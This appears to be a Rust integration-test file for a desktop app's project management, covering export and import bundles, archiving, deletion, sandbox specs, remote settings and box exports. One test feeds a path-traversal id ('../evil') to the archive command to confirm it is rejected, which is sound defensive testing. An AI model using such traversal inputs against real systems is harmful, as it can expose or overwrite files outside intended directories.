        for project in list.as_array_mut().unwrap() {
            if project["id"] == serde_json::Value::String(id.clone()) {
                project["remote"]["remote_only"] = serde_json::Value::Bool(true);
                assert!(project["mirror"].is_string(), "the stale pointer is in place");
            }
        }
        fs::write(&registry, serde_json::to_string_pretty(&list).unwrap()).unwrap();

        let preview = preview_project_export_blocking(id.clone()).expect("preview");
        assert!(preview.remote && preview.remote_only);
        assert_eq!(preview.mirror, None);
        assert_eq!((preview.files, preview.mirror_missing), (0, false));

        let bundle = home.join(concat!("ro.", app_lib::app_slug!(), "proj"));
        let err = export_project_blocking(full_export(&id, &bundle), &mut |_, _| {})
            .expect_err("this machine's copy is refused");
        assert!(err.starts_with(concat!(app_lib::app_upper!(), "_REMOTE_ONLY:")), "{err}");
        assert!(!bundle.exists(), "nothing may be written for a refused export");

        let mut req = full_export(&id, &bundle);
        req.include_mirror = false;
        export_project_blocking(req, &mut |_, _| {}).expect("export without the tree");
        let info = inspect_project_export_blocking(bundle.to_string_lossy().to_string()).expect("inspect");
        assert!(info.remote_only && !info.contents.mirror);
        assert_eq!(info.mirror, None);

        // Import on "another machine": the original is gone from here.
        let state = app_lib::storage::state_dir().join("remote-projects").join(&id);
        let list: Vec<serde_json::Value> = serde_json::from_str(&fs::read_to_string(&registry).unwrap()).unwrap();
        let others: Vec<_> = list.into_iter().filter(|p| p["id"] != serde_json::Value::String(id.clone())).collect();
        fs::write(&registry, serde_json::to_string_pretty(&others).unwrap()).unwrap();
        fs::remove_dir_all(&state).unwrap();

        let landing = tempdir_in_test_projects("transfer-ro-landing");
        let result = import_project_export_blocking(plain_import(&bundle, landing.path())).expect("import");
        assert_eq!(result.mirror, None);
        assert!(!result.entry.extra.contains_key("mirror"));
        assert_eq!(result.entry.extra["remote"]["remote_only"], true);
        assert!(!result.notes.iter().any(|n| n == "mirrorEmpty"), "{:?}", result.notes);
        assert!(!state.join("mirror").exists(), "no mirror folder is minted");
        assert!(state.join("project.json").is_file());

        // The same bundle with a tree: a plain Remote whose mirror is that tree.
        let mut zip = zip::ZipArchive::new(fs::File::open(&bundle).unwrap()).unwrap();
        let mut manifest: serde_json::Value = {
            let raw = zip.by_name(concat!(app_lib::app_slug!(), "-export.json")).unwrap();
            serde_json::from_reader(raw).unwrap()
        };
        drop(zip);
        manifest["contents"]["mirror"] = serde_json::Value::Bool(true);
        rewrite_bundle_manifest(&bundle, &manifest);
        let info = inspect_project_export_blocking(bundle.to_string_lossy().to_string()).expect("inspect");
        assert!(!info.remote_only, "a tree makes it a plain Remote");
        let list: Vec<serde_json::Value> = serde_json::from_str(&fs::read_to_string(&registry).unwrap()).unwrap();
        let others: Vec<_> = list.into_iter().filter(|p| p["id"] != serde_json::Value::String(id.clone())).collect();
        fs::write(&registry, serde_json::to_string_pretty(&others).unwrap()).unwrap();
        fs::remove_dir_all(&state).unwrap();
        let mut req = plain_import(&bundle, landing.path());
        req.mirror_parent = Some(mirror_parent.path().to_string_lossy().to_string());
        let mirrored = import_project_export_blocking(req).expect("import with a tree");
        let mirror = mirrored.mirror.expect("a plain Remote records its mirror");
        assert!(Path::new(&mirror).is_dir());
        assert!(mirrored.entry.extra["remote"].get("remote_only").is_none());
    });
}

/// Exporting without the file sections still produces a usable bundle: the
/// settings and tabs travel, the tree does not, and the import says so.
#[test]
fn a_metadata_only_export_imports_as_an_empty_folder_with_a_note() {
    with_isolated_home("transfer-meta-home", |home| {
        let target = tempdir_in_test_projects("transfer-meta-target");
        let entry = new_local_project("meta-project", target.path());
        let id = entry.id.clone();

        let bundle = home.join(concat!("meta.", app_lib::app_slug!(), "proj"));
        let mut req = full_export(&id, &bundle);
        req.include_files = false;
        let report = export_project_blocking(req, &mut |_, _| {}).expect("export");
        assert_eq!(report.files, 0);
        assert!(report.notes.iter().any(|n| n == "noFiles"));

        let landing = tempdir_in_test_projects("transfer-meta-landing");
        let result = import_project_export_blocking(plain_import(&bundle, landing.path()))
            .expect("import");
        assert!(result.notes.iter().any(|n| n == "noFiles"));
        assert_eq!(result.files, 0);
        assert!(PathBuf::from(&result.directory).is_dir());
        assert!(PathBuf::from(&result.directory).join("project.json").exists());
        assert!(!PathBuf::from(&result.directory).join("notes.txt").exists());
    });
}

#[test]
fn permanent_delete_removes_archived_project() {
    with_isolated_home("archive-del-home", |_| {
        let target = tempdir_in_test_projects("archive-del-target");
        let entry = new_local_project("del-project", target.path());
        let id = entry.id.clone();

        archive_project_blocking(id.clone(), "2026-07-01T00:00:00+00:00".to_string()).expect("archive");
        assert_eq!(list_archived_projects().unwrap().len(), 1);

        delete_archived_project_blocking(id.clone()).expect("delete forever");
        assert!(
            list_archived_projects().unwrap().is_empty(),
            "archive must be empty after permanent delete"
        );
        // Restoring a permanently-deleted project is an error (nothing to read).
        assert!(restore_archived_project_blocking(id).is_err());
    });
}

/// "Delete for good" on the pill: the folder, the entry and the state about it
/// go, nothing lands in the archive, and the other project stays.
#[test]
fn delete_for_good_removes_the_folder_and_leaves_other_projects() {
    use app_lib::commands::projects::{delete_project_forever_blocking, project_delete_preview_blocking};
    with_isolated_home("forever-home", |_| {
        let target = tempdir_in_test_projects("forever-target");
        for name in ["gone", "kept"] {
            fs::create_dir_all(target.path().join(name)).expect("project folder");
        }
        let gone = new_local_project("gone-project", &target.path().join("gone"));
        let kept = new_local_project("kept-project", &target.path().join("kept"));
        let folder = |entry: &app_lib::schema::projects::ProjectEntry| PathBuf::from(entry.directory().expect("folder"));
        fs::write(folder(&gone).join("data.bin"), vec![1u8; 200_000]).expect("data");

        let preview = project_delete_preview_blocking(gone.id.clone()).expect("preview");
        assert_eq!(preview.folders, vec![folder(&gone).to_string_lossy().to_string()]);
        assert!(!preview.partial && preview.unsynced.total == 0);

        delete_project_forever_blocking(gone.id.clone()).expect("delete for good");
        assert!(!folder(&gone).exists());
        assert!(folder(&kept).join("project.json").exists());
        assert!(list_archived_projects().unwrap().is_empty());
        let left: Vec<String> = get_projects().expect("projects").into_iter().map(|p| p.id).collect();
        assert!(left.contains(&kept.id) && !left.contains(&gone.id));
        assert!(delete_project_forever_blocking(gone.id).is_err());
    });
}

/// A folder that also holds another project never goes with this one.
#[test]
fn delete_for_good_refuses_a_folder_holding_another_project() {
    use app_lib::commands::projects::{delete_project_forever_blocking, project_delete_preview_blocking};
    with_isolated_home("forever-nested-home", |_| {
        let target = tempdir_in_test_projects("forever-nested");
        let outer = new_local_project("outer-project", target.path());
        let outer_dir = PathBuf::from(outer.directory().expect("folder"));
        fs::create_dir_all(outer_dir.join("inner")).expect("inner folder");
        new_local_project("inner-project", &outer_dir.join("inner"));
        assert!(project_delete_preview_blocking(outer.id.clone()).is_err());
        assert!(delete_project_forever_blocking(outer.id).unwrap_err().contains("inner-project"));
        assert!(outer_dir.exists());
    });
}

/// The popup's delete: only a project past the keep period goes, "keep" starts
/// the period over, and a restored project is left alone.
#[test]
fn only_a_due_archived_project_is_deleted_by_the_popup() {
    with_isolated_home("archive-due-home", |_| {
        let target = tempdir_in_test_projects("archive-due-target");
        let id = new_local_project("due-project", target.path()).id;
        let due = |id: &str| list_archived_projects().unwrap().iter().any(|p| p.id == id && p.due);

        // Archived now: not due, and the popup's delete refuses it.
        archive_project_blocking(id.clone(), chrono::Utc::now().to_rfc3339()).expect("archive");
        assert!(!due(&id));
        assert!(!delete_due_archived_project_blocking(id.clone()).expect("not due"));
        assert_eq!(list_archived_projects().unwrap().len(), 1);

        // Archived long ago: due, until kept.
        restore_archived_project_blocking(id.clone()).expect("restore");
        assert!(!delete_due_archived_project_blocking(id.clone()).expect("restored"));
        archive_project_blocking(id.clone(), "2026-01-01T00:00:00.000Z".to_string()).expect("archive");
        assert!(due(&id));
        keep_archived_project_blocking(id.clone()).expect("keep");
        assert!(!due(&id));
        assert!(!delete_due_archived_project_blocking(id.clone()).expect("kept"));

        // Archived anew, the old answer gone with the old manifest: due again.
        restore_archived_project_blocking(id.clone()).expect("restore");
        archive_project_blocking(id.clone(), "2026-01-01T00:00:00.000Z".to_string()).expect("archive");
        assert!(delete_due_archived_project_blocking(id.clone()).expect("due"));
        assert!(list_archived_projects().unwrap().is_empty());
        assert!(!delete_due_archived_project_blocking(id).expect("already gone"));
    });
}

/// An unreadable archive date never makes a project due.
#[test]
fn an_archived_project_with_a_bad_date_is_never_due() {
    with_isolated_home("archive-bad-date-home", |_| {
        let target = tempdir_in_test_projects("archive-bad-date-target");
        let id = new_local_project("bad-date-project", target.path()).id;
        archive_project_blocking(id.clone(), "long ago".to_string()).expect("archive");
        assert!(!list_archived_projects().unwrap()[0].due);
        assert!(!delete_due_archived_project_blocking(id).expect("refused"));
        assert_eq!(list_archived_projects().unwrap().len(), 1);
    });
}

/// "Clear archive" deletes whole trees, so it runs on a worker: the async
/// command still empties every archived project before it answers.
#[test]
fn clear_archive_deletes_every_archived_project_off_the_calling_thread() {
    with_isolated_home("archive-clear-home", |_| {
        for name in ["clear-a", "clear-b"] {
            let target = tempdir_in_test_projects(name);
            let id = new_local_project(name, target.path()).id;
            archive_project_blocking(id, "2026-07-01T00:00:00+00:00".to_string()).expect("archive");
        }
        assert_eq!(list_archived_projects().unwrap().len(), 2);

        app_core::rt::block_on(clear_archive()).expect("clear archive");
        assert!(list_archived_projects().unwrap().is_empty());
    });
}

/// The git toggle runs on workers now, so a second click no longer queues
/// behind the first on the window's thread. Two "disable git" at once must
/// both answer `none` — not one failing halfway through removing a `.git` the
/// other is removing too.
#[test]
fn concurrent_git_disable_toggles_both_succeed() {
    with_isolated_home("git-toggle-home", |_| {
        let target = tempdir_in_test_projects("git-toggle");
        let id = new_local_project("git-toggle", target.path()).id;
        let objects = target.path().join(".git").join("objects");
        for dir in 0..40 {
            let sub = objects.join(format!("{dir:02x}"));
            fs::create_dir_all(&sub).expect("objects dir");
            for file in 0..50 {
                fs::write(sub.join(format!("{file:038x}")), b"x").expect("object");
            }
        }
        let start = std::sync::Arc::new(std::sync::Barrier::new(2));
        let toggles: Vec<_> = (0..2)
            .map(|_| {
                let (id, start) = (id.clone(), start.clone());
                std::thread::spawn(move || {
                    start.wait();
                    set_project_git_disabled_blocking(id, true)
                })
            })
            .collect();
        for toggle in toggles {
            assert_eq!(toggle.join().expect("toggle thread").as_deref(), Ok("none"));
        }
        assert!(!target.path().join(".git").exists());
    });
}

/// Project containers, Phase 0: the toggle must be **spec-preserving** —
/// re-enabling used to write `SandboxSpec::default()`, wiping hand-tuned
/// `image`/`memory`/`network`/…. Only `enabled` flips now; the knobs survive a
/// disable/enable round-trip in BOTH stores. And an in-repo `Dockerfile` is
/// never adopted silently (O#143): the first enable must come back
/// `NeedsConfirmation`, and only an explicit matching decision writes it.
#[test]
fn set_project_sandbox_preserves_spec_and_confirms_dockerfile() {
    with_isolated_home("sandbox-home", |_| {
        let target = tempdir_in_test_projects("sandbox-target");
        let entry = new_local_project("sandbox-project", target.path());
        let id = entry.id.clone();

        // The project carries a root Dockerfile → enabling must ask first,
        // not adopt it — `docker build` would run its `RUN` steps as root.
        fs::write(target.path().join("Dockerfile"), "FROM debian:stable\n").expect("dockerfile");
        let outcome = set_project_sandbox_blocking(id.clone(), true, None).expect("enable");
        let source = match outcome {
            SandboxToggleOutcome::NeedsConfirmation { source } => source,
            SandboxToggleOutcome::Applied { .. } => {
                panic!("a detected Dockerfile must not be adopted without a decision")
            }
        };
        assert_eq!(source.value, "Dockerfile");

        // A decision naming the wrong hash (stale dialog / changed file) is
        // refused the same way, not silently applied.
        let stale = set_project_sandbox_blocking(
            id.clone(),
            true,
            Some(SandboxSourceDecision {
                hash: "not-the-real-hash".to_string(),
                adopt: true,
            }),
        )
        .expect("stale decision");
        assert!(matches!(
            stale,
            SandboxToggleOutcome::NeedsConfirmation { .. }
        ));

        // The matching decision applies it.
        let spec = match set_project_sandbox_blocking(
            id.clone(),
            true,
            Some(SandboxSourceDecision {
                hash: source.hash.clone(),
                adopt: true,
            }),
        )
        .expect("confirmed enable")
        {
            SandboxToggleOutcome::Applied { spec } => spec,
            SandboxToggleOutcome::NeedsConfirmation { .. } => {
                panic!("a matching decision must apply")
            }
        };
        assert!(spec.enabled);
        assert_eq!(spec.dockerfile.as_deref(), Some("Dockerfile"));

        // Hand-tune the knobs, then flip the toggle off and back on: every
        // field must survive; only `enabled` may change. Re-enabling must not
        // re-ask — the same content was already decided about.
        let tuned = SandboxSpec {
            enabled: true,
            scope: SandboxScope::Agents,
            image: None,
            dockerfile: Some("Dockerfile".to_string()),
            pids_limit: Some(256),
            memory: Some("4g".to_string()),
            cpus: None,
            network: Some("none".to_string()),
            readonly_rootfs: true,
            spec_source_hash: Some(source.hash.clone()),
            extra: Default::default(),
        };
        set_project_sandbox_spec(id.clone(), tuned).expect("store tuned spec");

        let off = match set_project_sandbox_blocking(id.clone(), false, None).expect("disable") {
            SandboxToggleOutcome::Applied { spec } => spec,
            SandboxToggleOutcome::NeedsConfirmation { .. } => panic!("disable never asks"),
        };
        assert!(!off.enabled);
        assert_eq!(
            off.memory.as_deref(),
            Some("4g"),
            "disable must not wipe the spec"
        );

        let on = match set_project_sandbox_blocking(id.clone(), true, None).expect("re-enable") {
            SandboxToggleOutcome::Applied { spec } => spec,
            SandboxToggleOutcome::NeedsConfirmation { .. } => {
                panic!("an already-decided, unchanged Dockerfile must not re-ask")
            }
        };
        assert!(on.enabled);
        assert_eq!(on.pids_limit, Some(256));
        assert_eq!(on.memory.as_deref(), Some("4g"));
        assert_eq!(on.network.as_deref(), Some("none"));
        assert!(on.readonly_rootfs);
        assert_eq!(on.dockerfile.as_deref(), Some("Dockerfile"));
        // …including the scope: a disable/enable round-trip must not quietly put
        // the user's shells back inside the container (or take them out of it).
        assert_eq!(on.scope, SandboxScope::Agents);

        // Both stores carry the tuned spec: the projects.json mirror (what the
        // spawn path reads) and the project's own project.json.
        let entry = get_projects()
            .expect("list")
            .into_iter()
            .find(|p| p.id == id)
            .expect("entry");
        let mirrored: SandboxSpec = serde_json::from_value(
            entry
                .extra
                .get("sandbox")
                .cloned()
                .expect("sandbox mirrored"),
        )
        .expect("parse mirrored spec");
        assert!(mirrored.enabled && mirrored.readonly_rootfs);
        assert_eq!(mirrored.pids_limit, Some(256));

        let project: app_lib::schema::project::Project = serde_json::from_str(
            &fs::read_to_string(&entry.local_file).expect("read project.json"),
        )
        .expect("parse project.json");
        let stored = project.sandbox.expect("project.json carries the spec");
        assert!(stored.enabled && stored.readonly_rootfs);
        assert_eq!(stored.network.as_deref(), Some("none"));
    });
}

/// A decline must stick until the file actually changes (or every enable
/// would re-ask forever), and a changed `Dockerfile` must re-ask even though
/// the earlier content was already decided about.
#[test]
fn set_project_sandbox_decline_sticks_until_dockerfile_changes() {
    with_isolated_home("sandbox-decline-home", |_| {
        let target = tempdir_in_test_projects("sandbox-decline-target");
        let entry = new_local_project("sandbox-decline-project", target.path());
        let id = entry.id.clone();

        fs::write(target.path().join("Dockerfile"), "FROM debian:stable\n").expect("dockerfile");
        let source = match set_project_sandbox_blocking(id.clone(), true, None).expect("enable") {
            SandboxToggleOutcome::NeedsConfirmation { source } => source,
            SandboxToggleOutcome::Applied { .. } => panic!("must ask first"),
        };

        let declined = match set_project_sandbox_blocking(
            id.clone(),
            true,
            Some(SandboxSourceDecision {
                hash: source.hash.clone(),
                adopt: false,
            }),
        )
        .expect("decline")
        {
            SandboxToggleOutcome::Applied { spec } => spec,
            SandboxToggleOutcome::NeedsConfirmation { .. } => panic!("a decision must apply"),
        };
        assert!(declined.enabled);
        assert_eq!(
            declined.dockerfile, None,
            "a decline must fall back to the default image, not build the declined file"
        );

        // Disable and re-enable: the decline is unchanged content, so no re-ask.
        set_project_sandbox_blocking(id.clone(), false, None).expect("disable");
        let still_declined = set_project_sandbox_blocking(id.clone(), true, None).expect("re-enable");
        assert!(
            matches!(still_declined, SandboxToggleOutcome::Applied { .. }),
            "an unchanged decline must not re-ask"
        );

        // Now the Dockerfile's content changes — even though the container is
        // already enabled, the next enable cycle must ask again.
        set_project_sandbox_blocking(id.clone(), false, None).expect("disable again");
        fs::write(
            target.path().join("Dockerfile"),
            "FROM debian:stable\nRUN echo hi\n",
        )
        .expect("rewrite dockerfile");
        let reasked = set_project_sandbox_blocking(id.clone(), true, None).expect("re-enable after change");
        match reasked {
            SandboxToggleOutcome::NeedsConfirmation { source: new_source } => {
                assert_ne!(
                    new_source.hash, source.hash,
                    "content changed, hash must move"
                );
            }
            SandboxToggleOutcome::Applied { .. } => {
                panic!("a changed Dockerfile must re-ask, not reuse the old decision")
            }
        }
    });
}

/// O#59: a project's remote-control override writes into both stores (the
/// `projects.json` mirror `commands::terminal` reads, and `project.json` for
/// display/export) and clears cleanly back to "inherit the global setting".
#[test]
fn set_project_remote_control_writes_both_stores_and_clears() {
    with_isolated_home("remote-control-home", |_| {
        let target = tempdir_in_test_projects("remote-control-target");
        let entry = new_local_project("remote-control-project", target.path());
        let id = entry.id.clone();

        let off = set_project_remote_control(id.clone(), Some(false)).expect("force off");
        assert_eq!(off, Some(false));

        let mirrored = get_projects()
            .expect("list")
            .into_iter()
            .find(|p| p.id == id)
            .expect("entry");
        assert_eq!(
            mirrored
                .extra
                .get("remote_control")
                .and_then(|v| v.as_bool()),
            Some(false),
            "the projects.json mirror is what the spawn path reads"
        );
        let project: app_lib::schema::project::Project = serde_json::from_str(
            &fs::read_to_string(&mirrored.local_file).expect("read project.json"),
        )
        .expect("parse project.json");
        assert_eq!(project.remote_control, Some(false));

        let cleared = set_project_remote_control(id.clone(), None).expect("clear override");
        assert_eq!(cleared, None);
        let mirrored = get_projects()
            .expect("list")
            .into_iter()
            .find(|p| p.id == id)
            .expect("entry");
        assert!(
            !mirrored.extra.contains_key("remote_control"),
            "clearing must remove the field, not store null"
        );
    });
}

/// Legacy specs (predating the `dockerfile` field) parse unchanged, and a spec
/// carrying it round-trips.
#[test]
fn sandbox_spec_roundtrips_and_reads_legacy_shape() {
    let legacy: SandboxSpec =
        serde_json::from_str(r#"{"enabled":true,"image":"img:1","memory":"2g"}"#)
            .expect("legacy spec parses");
    assert!(legacy.enabled);
    assert_eq!(legacy.image.as_deref(), Some("img:1"));
    assert_eq!(legacy.dockerfile, None);

    let spec = SandboxSpec {
        enabled: true,
        dockerfile: Some("docker/Dockerfile.dev".to_string()),
        ..Default::default()
    };
    let back: SandboxSpec =
        serde_json::from_str(&serde_json::to_string(&spec).expect("serialize")).expect("parse");
    assert_eq!(back.dockerfile.as_deref(), Some("docker/Dockerfile.dev"));
}

#[test]
fn archive_rejects_traversal_ids_and_missing_projects() {
    with_isolated_home("archive-guard-home", |_| {
        assert!(archive_project_blocking("../evil".to_string(), "x".to_string()).is_err());
        assert!(archive_project_blocking("no-such-id".to_string(), "x".to_string()).is_err());
    });
}

/// The auto-connect opt-in has to survive a restart, and it is read from
/// `projects.json` (the always-local source of truth for a remote project, whose
/// own `project.json` may live behind the host) — so both copies must carry it, and
/// clearing it must *remove* the field rather than store `false`, so an opted-out
/// project is byte-identical to one that never opted in.
#[test]
fn set_project_auto_connect_writes_both_copies_and_clears() {
    with_isolated_home("auto-connect-home", |_| {
        let mirror_parent = tempdir_in_test_projects("auto-connect-mirror");
        let entry = create_project_blocking(CreateProjectRequest {
            name: "auto-connect".to_string(),
            directory: String::new(),
            description: None,
            git_type: Some("none".to_string()),
            git_provider: None,
            skip_scaffold: true,
            remote: Some(RemoteSpec {
                user: Some("alice".to_string()),
                host: "nonexistent.invalid".to_string(),
                port: None,
                remote_path: "/home/alice/work".to_string(),
                openvpn: None,
                auto_connect: None,
                key_auth: None,
                persist_sessions: None,
                agent_dir: None,
                vm: None,
                remote_only: None,
                label: None,
                extra: Default::default(),
            }),
            remote_only: false,
            mirror_parent: Some(mirror_parent.path().to_string_lossy().to_string()),
            vm: None,
        })
        .expect("create remote project");

        // Reads `auto_connect` off the entry's flattened `remote` in projects.json.
        let registered = |id: &str| -> Option<bool> {
            get_projects()
                .expect("get projects")
                .into_iter()
                .find(|p| p.id == id)?
                .extra
                .get("remote")?
                .get("auto_connect")?
                .as_bool()
        };
        let on_disk = |local_file: &str| -> Option<bool> {
            load_project_blocking(local_file.to_string())
                .expect("load project.json")
                .remote?
                .auto_connect
        };

        assert_eq!(registered(&entry.id), None, "starts opted out");

        assert!(set_project_auto_connect(entry.id.clone(), true).expect("opt in"));
        assert_eq!(registered(&entry.id), Some(true));
        assert_eq!(on_disk(&entry.local_file), Some(true));

        assert!(!set_project_auto_connect(entry.id.clone(), false).expect("opt out"));
        assert_eq!(registered(&entry.id), None, "cleared, not stored as false");
        assert_eq!(on_disk(&entry.local_file), None);
    });
}

/// A local project has no SSH connection to automate, so the opt-in must be
/// refused rather than silently written into a spec that doesn't exist.
#[test]
fn set_project_auto_connect_rejects_local_and_unknown_projects() {
    with_isolated_home("auto-connect-local-home", |_| {
        let target = tempdir_in_test_projects("auto-connect-local");
        let entry = create_project_blocking(CreateProjectRequest {
            name: "local-project".to_string(),
            directory: target.path().join("project").to_string_lossy().to_string(),
            description: None,
            git_type: Some("none".to_string()),
            git_provider: None,
            skip_scaffold: true,
            remote: None,
            remote_only: false,
            mirror_parent: None,
            vm: None,
        })
        .expect("create local project");

        assert!(set_project_auto_connect(entry.id, true).is_err());
        assert!(set_project_auto_connect("no-such-id".to_string(), true).is_err());
    });
}

/// A phone's new project (`create_project_for_phone`): always
/// `<projects root>/<folder>`, scaffolded as the desktop's New project does by
/// default, and open to the asking phone alone. A blank or unusable name, a
/// taken folder and a phone that is no longer paired are refused.
#[test]
fn a_phone_creates_a_project_only_in_the_projects_folder() {
    use app_lib::commands::projects::{create_project_for_phone, PhoneProjectRefusal};
    with_isolated_home("phone-project-home", |_| {
        let device = "a".repeat(27);
        let control = app_lib::storage::state_dir().join("mobile-control");
        fs::create_dir_all(&control).expect("control dir");
        let devices = control.join("devices.json");
        let paired = serde_json::json!({
            "schema": 1,
            "devices": [{ "id": device, "name": "Phone", "public_key": "k", "created_at": 0 }],
        });
        fs::write(&devices, paired.to_string()).expect("devices.json");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(&devices, fs::Permissions::from_mode(0o600)).expect("private devices.json");
        }

        assert_eq!(create_project_for_phone("   ", &device), Err(PhoneProjectRefusal::InvalidName));
        assert_eq!(create_project_for_phone("!!!", &device), Err(PhoneProjectRefusal::InvalidName));
        assert_eq!(
            create_project_for_phone(&"x".repeat(81), &device),
            Err(PhoneProjectRefusal::InvalidName)
        );
        if !app_lib::services::tmux_local::tmux_available() {
            assert!(matches!(
                create_project_for_phone("My Paper", &device),
                Err(PhoneProjectRefusal::Unavailable(_))
            ));
            return;
        }
        assert!(matches!(
            create_project_for_phone("My Paper", &"b".repeat(27)),
            Err(PhoneProjectRefusal::Unavailable(_))
        ));

        let id = create_project_for_phone("  My Paper ", &device).expect("created");
        let folder = app_lib::paths::projects_root().join("my-paper");
        let entry = get_projects()
            .expect("projects")
            .into_iter()
            .find(|p| p.id == id)
            .expect("registered");
        assert_eq!(entry.name, "My Paper");
        assert_eq!(entry.status, "active");
        assert_eq!(entry.local_file, folder.join("project.json").to_string_lossy());
        assert!(folder.join("AGENTS.md").is_file());
        assert_eq!(entry.extra[app_lib::brand::MOBILE_ACCESS_KEY], serde_json::json!(true));
        assert_eq!(entry.extra[app_lib::brand::MOBILE_DEVICES_KEY], serde_json::json!([device]));

        assert_eq!(create_project_for_phone("my paper", &device), Err(PhoneProjectRefusal::Exists));
        assert_eq!(get_projects().expect("projects").len(), 1);
    });
}

/// A project set exported from a box carries the box section: its folder
/// files, the user's own text in the agent docs, its tabs and conversations,
/// and the members as exported — and none of what a refresh makes again (the
/// member links, their manifest, the generated block).
#[test]
fn a_set_exported_from_a_box_carries_the_box_section() {
    use app_lib::commands::boxes::{create_box, ensure_box_folder, get_boxes, save_boxes};
    use app_lib::commands::project_transfer::box_section::{
        preview_box_export_blocking, BoxManifest, BOX_MANIFEST,
    };
    use app_lib::commands::project_transfer::set::{export_project_set_blocking, ExportSetRequest, SET_MANIFEST};
    use app_lib::schema::boxes::BoxRelation;
    use app_lib::services::agent_home;
    use std::io::Read;

    with_isolated_home("transfer-box-home", |_home| {
        let first = tempdir_in_test_projects("transfer-box-a");
        let second = tempdir_in_test_projects("transfer-box-b");
        let third = tempdir_in_test_projects("transfer-box-c");
        let a = new_local_project("box-alpha", first.path());
        let b = new_local_project("box-beta", second.path());
        let c = new_local_project("box-gamma", third.path());

        let created = create_box(
            "Trip".to_string(),
            Some(vec![a.id.clone(), b.id.clone(), c.id.clone()]),
            Some("#336699".to_string()),
        )
        .expect("create box");
        let folder = PathBuf::from(ensure_box_folder(created.id.clone()).expect("folder").folder.expect("has folder"));
        let scope = format!("box:{}", created.id);

        // Relations: one between two exported members, one reaching the member
        // that is left out of the export.
        let mut boxes = get_boxes().unwrap();
        boxes[0].relations = vec![
            BoxRelation { source: a.id.clone(), target: b.id.clone(), kind: Some("dep".into()), ..Default::default() },
            BoxRelation { source: b.id.clone(), target: c.id.clone(), ..Default::default() },
        ];
        save_boxes(boxes).expect("save relations");

        // The user's own files, a doc with the user's text under the generated
        // block (and its title), and docs that are only generated.
        fs::write(folder.join("plan.txt"), "the plan\n").unwrap();
        fs::create_dir_all(folder.join("sub")).unwrap();
        fs::write(folder.join("sub").join("deep.txt"), "deep\n").unwrap();
        let claude = fs::read_to_string(folder.join("CLAUDE.md")).expect("generated doc");
        assert!(claude.contains("box-links"), "the doc starts with a generated block");
        fs::write(folder.join("CLAUDE.md"), format!("{claude}\nmy own rules\n")).unwrap();
        #[cfg(unix)]
        {
            let elsewhere = tempdir_in_test_projects("transfer-box-elsewhere");
            std::os::unix::fs::symlink(elsewhere.path(), folder.join("mine")).unwrap();
            let links: Vec<String> = fs::read_dir(&folder)
                .unwrap()
                .filter_map(Result::ok)
                .filter(|e| e.path().symlink_metadata().is_ok_and(|m| m.file_type().is_symlink()))
                .map(|e| e.file_name().to_string_lossy().to_string())
                .collect();
            assert!(links.contains(&"box-alpha".to_string()), "member links exist: {links:?}");
        }

        // The box's tabs and one conversation.
        let session_dir = app_lib::storage::project_session_dir(&scope);
        fs::create_dir_all(&session_dir).unwrap();
        fs::write(
            session_dir.join("terminals.json"),
            serde_json::json!({ "tabLayout": [{ "key": "t1", "label": "Shell", "cmd": "bash", "cwd": folder.to_string_lossy() }] }).to_string(),
        )
        .unwrap();
        let history = agent_home::scope_home(Some(&scope)).join(".claude").join("projects").join("x");
        fs::create_dir_all(&history).unwrap();
        fs::write(history.join("s1.jsonl"), "{\"sessionId\":\"s1\"}\n").unwrap();

        let preview = preview_box_export_blocking(created.id.clone()).expect("preview");
        assert_eq!(preview.name, "Trip");
        assert_eq!(preview.member_ids, [a.id.clone(), b.id.clone(), c.id.clone()]);
        assert!(preview.has_folder);
        // plan.txt, sub/deep.txt and the doc's own text; not the links.
        assert_eq!(preview.folder_files, 3, "{preview:?}");
        assert_eq!(preview.tabs, 1);
        assert_eq!(preview.agent_history_files, 1);

        let set_path = first.path().join(concat!("trip.", app_lib::app_slug!(), "proj"));
        let request = |box_id: Option<String>, agents: bool| ExportSetRequest {
            project_ids: vec![a.id.clone(), b.id.clone()],
            dest_path: set_path.to_string_lossy().to_string(),
            include_files: true,
            include_git: true,
            include_session: true,
            include_mirror: true,
            skip_rebuildable: true,
            include_agent_history: agents,
            host_copy: Vec::new(),
            box_id,
        };
        let report = export_project_set_blocking(request(Some(created.id.clone()), true), &mut |_, _, _, _| {})
            .expect("export set with a box");
        let outcome = report.box_report.as_ref().expect("a box outcome");
        assert_eq!(outcome.error, None);
        assert_eq!(outcome.name, "Trip");
        assert_eq!(outcome.files, 4, "three folder files and one conversation");

        let mut outer = zip::ZipArchive::new(fs::File::open(&set_path).unwrap()).unwrap();
        let set_manifest: serde_json::Value =
            serde_json::from_reader(outer.by_name(SET_MANIFEST).unwrap()).unwrap();
        let record = &set_manifest["box"];
        assert_eq!(record["boxId"], created.id.as_str());
        assert_eq!(record["name"], "Trip");
        let file = record["file"].as_str().unwrap().to_string();
        assert_eq!(file, format!("box/box.{}", app_lib::commands::project_transfer::BUNDLE_EXTENSION));
        let mut inner_bytes = Vec::new();
        {
            let mut entry = outer.by_name(&file).unwrap();
            assert_eq!(entry.compression(), zip::CompressionMethod::Stored);
            entry.read_to_end(&mut inner_bytes).unwrap();
        }
        assert_eq!(record["bytes"].as_u64().unwrap(), inner_bytes.len() as u64);

        let mut inner = zip::ZipArchive::new(std::io::Cursor::new(inner_bytes)).unwrap();
        let names: Vec<String> = inner.file_names().map(|n| n.unwrap().to_string()).collect();
        let has = |n: &str| names.iter().any(|x| x == n);
        assert!(has("folder/plan.txt") && has("folder/sub/deep.txt") && has("folder/CLAUDE.md"), "{names:?}");
        assert!(has("agents/home/.claude/projects/x/s1.jsonl"), "{names:?}");
        for generated in ["box-alpha", "box-beta", "box-gamma"] {
            assert!(!names.iter().any(|n| n.starts_with(&format!("folder/{generated}"))), "{generated} link: {names:?}");
        }
        assert!(
            !names.iter().any(|n| n.contains("box-links.json")),
            "the links manifest is made again on import: {names:?}"
        );
        // GEMINI.md and AGENTS.md hold only the generated block: not carried.
        assert!(!has("folder/GEMINI.md") && !has("folder/AGENTS.md"), "{names:?}");
        let mut doc = String::new();
        inner.by_name("folder/CLAUDE.md").unwrap().read_to_string(&mut doc).unwrap();
        assert_eq!(doc, "my own rules\n");
        #[cfg(unix)]
        {
            assert!(inner.by_name("folder/mine").unwrap().is_symlink(), "a link of the user's travels as a link");
        }

        let manifest: BoxManifest = serde_json::from_reader(inner.by_name(BOX_MANIFEST).unwrap()).unwrap();
        assert_eq!((manifest.format, manifest.name.as_str()), (1, "Trip"));
